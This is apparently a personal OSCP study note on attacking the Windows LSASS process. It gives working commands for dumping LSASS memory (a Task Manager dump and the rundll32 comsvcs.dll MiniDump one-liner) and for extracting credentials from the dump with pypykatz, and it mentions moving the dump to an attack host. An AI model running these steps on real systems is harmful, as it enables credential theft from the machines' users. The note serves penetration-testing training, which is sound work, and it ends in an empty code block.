---
title: Attacking LSASS
type: note
permalink: oscp/techniques/password-cracking/attacking-lsass
---

## Overview

- Responsible for enforcing security policies, handling user auth, and storing sensitive credentials in memory
![[Pasted image 20261227181426.png]]

- After logging in, LSASS:
	  1) Caches credentials locally in memory
	  2) Creates an access token
	  3) Enforces Security Policies
	  4) Writes to windows' security log

---

## Dumping LSASS process memory

#### Using Task Manager
![[Pasted image 20261227182731.png]]

1) Open task manager
2) Select Processes
3) Find and right click *Local Security Authority Process*
4) Select *Create Dump File*

- After doing the above steps a file called `lsass.DMP` is saved to `%temp%` 
	- This can be transferred to attack host
#### Rundll32.exe & Comsvcs.dll method

#### 1) Find PID of `lsass.exe` in Command prompt
```cmd
tasklist /svc
```
- `Get-Process lsass` can be used in Powershell

#### 2) Create a dump file using Powershell
```powershell
rundll32 C:\windows\system32\comsvcs.dll, MiniDump <PID OF LSASS> C:\lsass.dmp full
```

- From here transfer the `lsass.dmp` file to attack host using impacket's `smbserver.py`

---

## Using Pypykatz to extract credentials

#### Running `pypykatz`
```bash
pypykatz lsa minidump <PATH TO LSASS.DMP>
```

#### Useful info from dump using `pypykatz`
```bash
```